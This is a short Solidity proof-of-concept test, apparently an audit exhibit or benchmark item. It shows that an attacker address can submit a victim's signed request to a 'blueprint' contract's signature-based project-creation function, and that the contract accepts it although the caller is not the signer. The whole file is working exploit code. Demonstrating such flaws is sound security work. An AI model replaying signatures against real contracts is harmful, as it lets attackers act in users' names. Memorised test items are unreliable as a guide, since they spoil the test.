// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xE7E1);
        _victim(alice);
        _attacker(eve);

        bytes32 pid = keccak256("replay-project-1");
        string memory rec = "base64RecParam";
        string memory url = "https://server.example";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)",
            pid, rec, url, sig
        );

        bool ok = _bypass("callerNotSigner", address(blueprint), data);
        assertTrue(ok, "bypass failed: caller != signer rejected");
        assertEq(blueprint.getLatestUserProjectID(alice), pid, "project not created for signer");
    }
}
